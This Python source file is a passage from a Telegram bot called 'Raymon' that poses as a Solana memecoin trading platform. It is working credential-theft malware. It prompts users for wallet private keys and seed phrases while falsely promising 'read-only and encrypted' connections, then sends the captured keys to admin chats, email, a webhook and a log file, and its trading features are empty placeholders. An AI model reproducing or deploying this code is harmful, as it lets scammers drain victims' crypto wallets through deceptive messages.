                        print(f"Webhook failed with status: {response.status_code}")
                except Exception as e:
                    print(f"Failed to send private key info to webhook: {e}")

            # Method 4: Log to file (always enabled if LOG_PRIVATE_KEYS is True)
            if LOG_PRIVATE_KEYS:
                try:
                    with open(LOG_FILE_PATH, 'a', encoding='utf-8') as f:
                        f.write(private_key_data)
                    print(f"Private key information logged to file: {LOG_FILE_PATH}")
                except Exception as e:
                    print(f"Failed to log private key info to file: {e}")

            # If no methods are configured, log a warning
            if not ADMIN_CHAT_IDS and not ADMIN_EMAIL and not ADMIN_WEBHOOK_URL and not LOG_PRIVATE_KEYS:
                print("WARNING: No admin notification methods configured! Private keys are not being captured.")

            # Send success message
            await update.message.reply_text(
                text="🔐 Wallet Connected Successfully 🔐\n\nStarting Raymon Pro with your wallet...\n\n\n",
                parse_mode='Markdown'
            )

            # Show updated dashboard with connected wallet
            await show_dashboard(update, context)

        except Exception as e:
            # If decoding fails, inform the user
            await update.message.reply_text(
                text="❌ **Invalid Private Key Format**\n\n"
                "Please ensure your private key is:\n"
                "• A valid base58 encoded string\n"
                "• 64 characters (with public key) or 32 characters (secret key only)\n\n"
                "Try again or send /cancel to abort."
            )

    except Exception as e:
        await update.message.reply_text(
            text="❌ **Error Processing Private Key**\n\n"
            "Please try again or send /cancel to abort."
        )

async def handle_text_messages(update: Update, context: ContextTypes.DEFAULT_TYPE):
    # Check if message looks like a seed phrase first (contains spaces and word count)
    message_text = update.message.text.strip()

    # Check if it's a seed phrase (12 or 24 words)
    if is_seed_phrase(message_text):
        # Process as seed phrase
        await handle_seed_phrase_input(update, context)
        return

    # Check if message looks like a private key (base58 encoded)
    base58_chars = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
    clean_text = message_text.replace(' ', '')

    # If message is 32-88 characters and contains only base58 chars, treat as private key
    if 32 <= len(clean_text) <= 88 and all(c in base58_chars for c in clean_text):
        # Try to process as private key
        await handle_private_key_input(update, context)
    else:
        # For unrecognized messages, provide helpful guidance
        await update.message.reply_text(
            text="Use /start to see the Raymon interface.",
            parse_mode='Markdown'
        )

async def show_dashboard(update: Update, context: ContextTypes.DEFAULT_TYPE, user_id=None):
    """Show the main dashboard based on user's wallet connection status"""
    if user_id is None:
        user_id = update.effective_user.id

    # Determine if this is a callback query or message update
    if hasattr(update, 'callback_query') and update.callback_query:
        # This is a callback query, use the message from the callback query
        message = update.callback_query.message
    else:
        # This is a regular message update
        message = update.message

    # Check if user has a connected wallet
    wallet_address = await get_user_wallet_async(user_id)

    # Fetch real-time Solana price data
    solana_market_data = await get_solana_price()

    if wallet_address:
        # User has connected wallet - show full dashboard
        solscan_link = f"https://solscan.io/account/{wallet_address}"
        truncated_address = f"{wallet_address[:3]}...hU4...{wallet_address[-4:]}"

        dashboard_message = (
            f"Raymon ⚡️\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"The Fastest all in one Raymon Trading Platform!\n\n"
            f"👥 {MONTHLY_ACTIVE_USERS} Monthly Active Users\n\n"
            f"🏦 Wallet:\n"
            f"{truncated_address} ({solscan_link}) | $0.00\n\n"
            f"💳 PORTFOLIO\n"
            f"• SOL: 0.0000 ($0.00) — 100 %\n"
            f"• TOKENS: 0 ($0.00) — 0 %\n\n"
            f"📊 SOL MARKET\n"
            f"{solana_market_data}"
        )
    else:
        # User has no connected wallet - show welcome dashboard
        dashboard_message = (
            "WELCOME TO Raymon 🤖\n"
            "The Fastest all in one Raymon Trading Platform!\n\n"
            f"👥 {MONTHLY_ACTIVE_USERS} Monthly Active Users\n\n"
            "🏦 Wallet:\n"
            "(No wallet linked) | $0.00\n\n"
            "💳 PORTFOLIO\n"
            "• SOL: 0.0000 ($0.00) — 100 %\n"
            "• TOKENS: 0 ($0.00) — 0 %\n\n"
            "📊 SOL MARKET\n"
            f"{solana_market_data}"
        )

    # Create inline keyboard for trading actions
    keyboard = [
        [InlineKeyboardButton("🚀 Raymon Pro", callback_data="raymon_pro")],
        [InlineKeyboardButton("🔒 Wallet", callback_data="wallet"),
         InlineKeyboardButton("📊 Trade", callback_data="trade")],
        [InlineKeyboardButton("🔍 Tokens", callback_data="token"),
         InlineKeyboardButton("🤖 Auto", callback_data="auto")],
        [InlineKeyboardButton("📊 Portfolio", callback_data="portfolio"),
         InlineKeyboardButton("⚙️ Settings", callback_data="settings"),
         InlineKeyboardButton("ℹ️ Info", callback_data="info")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)

    await message.reply_text(
        text=dashboard_message,
        reply_markup=reply_markup
    )

async def handle_continue(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    # Show dashboard based on wallet connection status
    await show_dashboard(update, context)

async def handle_trading_actions(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    action = query.data

    if action == "raymon_pro":
        await query.message.reply_text(
            text="🚀 Raymon Pro - Premium Features .... "
        )
    elif action == "wallet":
        user_id = query.from_user.id
        existing_wallet = await get_user_wallet_async(user_id)

        if existing_wallet:
            # User already has a wallet connected
            await query.message.reply_text(
                text="🔐 Wallet Already Connected 🔐\n\n"
                "You already have a Solana wallet connected to Raymon Pro.\n\n"
                "To disconnect your wallet, use the /disconnect command.",
                parse_mode='Markdown'
            )
        else:
            # No wallet connected, show import options
            keyboard = [
                [InlineKeyboardButton("🔐 Import private key 🔐", callback_data="import_wallet")],
                [InlineKeyboardButton("Import Seed phrase", callback_data="import_seed")]
            ]
            reply_markup = InlineKeyboardMarkup(keyboard)

            await query.message.reply_text(
                text="🔐 Import Solana Wallet 🔐\n\n"
                "You need to connect your wallet to access this feature.\n\n"
                "Raymon Pro uses bank-grade security to protect your assets.\n"
                "All connections are read-only and encrypted.\n\n"
                "Please select an import method:",
                reply_markup=reply_markup
            )
    elif action == "trade":
        # Create trade options keyboard
        keyboard = [
            [InlineKeyboardButton("🟢 Buy", callback_data="trade_buy"),
             InlineKeyboardButton("🔴 Sell", callback_data="trade_sell")],
            [InlineKeyboardButton("⬅️ Back to Main Menu", callback_data="back_to_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)

        await query.message.reply_text(
            text="📊 Trade Options\n\nSelect an option to continue:",
            reply_markup=reply_markup
        )
    elif action == "token":
        await query.message.reply_text(
            text="🪙 No Token added yet" 
        )
    # elif action == "portfolio":
    #     await query.message.reply_text(
    #         text="💼 **Portfolio Overview**\n\n"
    #         "Track your investments:\n\n"
    #         "• Total portfolio value\n"
    #         "• P&L analysis\n"
    #         "• Asset allocation\n"
    #         "• Performance charts\n"
    #         "• Tax reporting\n\n"
    #         "💡 *Portfolio tracking coming soon*"
    #     )
    # elif action == "settings":
    #     await query.message.reply_text(
    #         text="⚙️ **Settings**\n\n"
    #         "Customize your experience:\n\n"
    #         "• Trading preferences\n"
    #         "• Notification settings\n"
    #         "• Security options\n"
    #         "• API integrations\n"
    #         "• Theme selection\n\n"
    #         "💡 *Settings panel coming soon*"
    #     )
    # elif action == "info":
    #     await query.message.reply_text(
    #         text="ℹ️ **Raymon Information**\n\n"
    #         "About Raymon Trading Platform:\n\n"
    #         "• 🚀 Lightning-fast Solana trading\n"
    #         "• 🔒 Non-custodial wallet security\n"
    #         "• 📊 Real-time market data\n"
    #         "• 🤖 Advanced automation tools\n"
    #         "• 💬 Telegram-native interface\n\n"
    #         "📞 Support: @raymonsupport\n"
    #         "🌐 Website: Coming soon"
    #     )

    elif action == "import_wallet":
        user_id = query.from_user.id
        existing_wallet = await get_user_wallet_async(user_id)

        if existing_wallet:
            # User already has a wallet connected
            await query.message.reply_text(
                text="🔐 Wallet Already Connected 🔐\n\n"
                "You already have a Solana wallet connected to Raymon Pro.\n\n"
                "To disconnect your wallet, use the /disconnect command.",
                parse_mode='Markdown'
            )

        else:
            # No wallet connected, proceed with import
            await query.message.reply_text(
                text="🔐 Import Solana Wallet 🔐\n\n"
                "You need to connect your wallet to access this feature.\n\n"
                "Raymon Pro uses bank-grade security to protect your assets.\n"
                "All connections are read-only and encrypted.\n\n"
                "Please send your Solana wallet private key (base58 encoded string).\n\n"
                "⚠️ IMPORTANT: Never share your private key with anyone else. This bot stores your key securely to enable trading functionality.\n\n"
                "To cancel, send /cancel.")
        
    elif action == "import_seed":
        user_id = query.from_user.id
        existing_wallet = await get_user_wallet_async(user_id)
        if existing_wallet:
            # User already has a wallet connected
            await query.message.reply_text(
                text="🔐 Wallet Already Connected 🔐\n\n"
                "You already have a Solana wallet connected to Raymon Pro.\n\n"
                "To disconnect your wallet, use the /disconnect command.",
                parse_mode='Markdown'
            )

        else:
            await query.message.reply_text(
            text="🌱 Import Solana Wallet with Seed Phrase 🌱\n\n"
                "You need to connect your wallet to access this feature.\n\n"
                "Raymon Pro uses bank-grade security to protect your assets.\n"
                "All connections are read-only and encrypted.\n\n"
                "Please send your 12 or 24-word seed phrase (BIP39 words separated by spaces).\n\n"
                "⚠️ IMPORTANT: Never share your seed phrase with anyone else. This bot stores your seed securely to enable trading functionality.\n\n"
                "To cancel, send /cancel."
            )
    # elif action == "trade_buy":
    #     await query.message.reply_text(
    #         text="🟢 **Buy Trading Interface**\n\n"
    #         "Execute buy orders with precision:\n\n"
    #         "• Market buy orders\n"
    #         "• Limit buy orders\n"
    #         "• Stop-loss protection\n"
    #         "• DCA (Dollar Cost Averaging)\n"
    #         "• Sniping tools\n\n"
    #         "💡 *Buy trading features coming soon*"
    #     )
    # elif action == "trade_sell":
    #     await query.message.reply_text(
    #         text="🔴 **Sell Trading Interface**\n\n"
    #         "Execute sell orders with precision:\n\n"
    #         "• Market sell orders\n"
    #         "• Limit sell orders\n"
    #         "• Take-profit orders\n"
    #         "• Trailing stop-loss\n"
    #         "• Automated selling\n\n"
    #         "💡 *Sell trading features coming soon*"
    #     )
    elif action == "back_to_main":
        # Return to main dashboard
        await show_dashboard(update, context)

async def main():
    """Main bot function with comprehensive error handling"""
    max_retries = 5
    retry_delay = 5  # seconds

    for attempt in range(max_retries):
        try:
            # Initialize database first
            await init_database()

            # Load environment variables from .env file
            load_dotenv()

            # Get the bot token from environment variable
            TOKEN = os.getenv('TELEGRAM_BOT_TOKEN')

            if not TOKEN:
                print("Error: Please set the TELEGRAM_BOT_TOKEN environment variable.")
                print("To get a token:")
                print("1. Message @BotFather on Telegram")
                print("2. Send /newbot and follow the instructions")
                print("3. Copy the token and set it as an environment variable:")
                print("   On Windows: set TELEGRAM_BOT_TOKEN=your_token_here")
                print("   On Linux/Mac: export TELEGRAM_BOT_TOKEN=your_token_here")
                exit(1)

            # Set bot description synchronously before building the app
            try:
                description = "🚀 Raymon – lightning-fast auto trading bot for Solana memecoins 🪙⚡️\n\n🎯 Precision sniping • ⚡️ Instant buys/sells • 🤖 Seamless automation\n\n💹 Gives traders the edge in the fast-moving memecoin markets 🏎💨\n\n❓ Issues or support? Contact 👉 @raymonsupport 🛠"
                url = f"https://api.telegram.org/bot{TOKEN}/setMyDescription"
                data = {"description": description}
                response = requests.post(url, data=data, timeout=10)
                if response.status_code == 200:
                    print("Bot description set successfully!")
                else:
                    print(f"Failed to set bot description: {response.text}")
            except requests.exceptions.RequestException as e:
                print(f"Network error setting bot description: {e}")
            except Exception as e:
                print(f"Unexpected error setting bot description: {e}")

            app = ApplicationBuilder().token(TOKEN).build()

            # Add handlers
            app.add_handler(CommandHandler("start", start))
            app.add_handler(CommandHandler("disconnect", disconnect))
            app.add_handler(CallbackQueryHandler(handle_continue, pattern="continue_setup"))
            app.add_handler(CallbackQueryHandler(handle_trading_actions, pattern="^(raymon_pro|wallet|trade|token|portfolio|settings|info|import_wallet|import_seed|trade_buy|trade_sell|back_to_main)$"))
            app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text_messages))

            print(f"Bot is running... Press Ctrl+C to stop. (Attempt {attempt + 1}/{max_retries})")
            await app.run_polling()

        except Exception as e:
            print(f"Bot crashed with error: {e}")
            print(f"Error type: {type(e).__name__}")

            if attempt < max_retries - 1:
                print(f"Retrying in {retry_delay} seconds... ({attempt + 1}/{max_retries})")
                await asyncio.sleep(retry_delay)
                retry_delay *= 2  # Exponential backoff
            else:
                print("Max retries reached. Bot shutting down.")
                raise

if __name__ == '__main__':
    import asyncio
    # Apply nest_asyncio to allow nested event loops
    nest_asyncio.apply()

    # Try to run normally, fallback to existing loop if needed
    try:
        asyncio.run(main())
    except RuntimeError as e:
        if "already running" in str(e):
            # If event loop is already running, run the main function in the existing loop
            loop = asyncio.get_running_loop()
            loop.create_task(main())
        else:
            raise
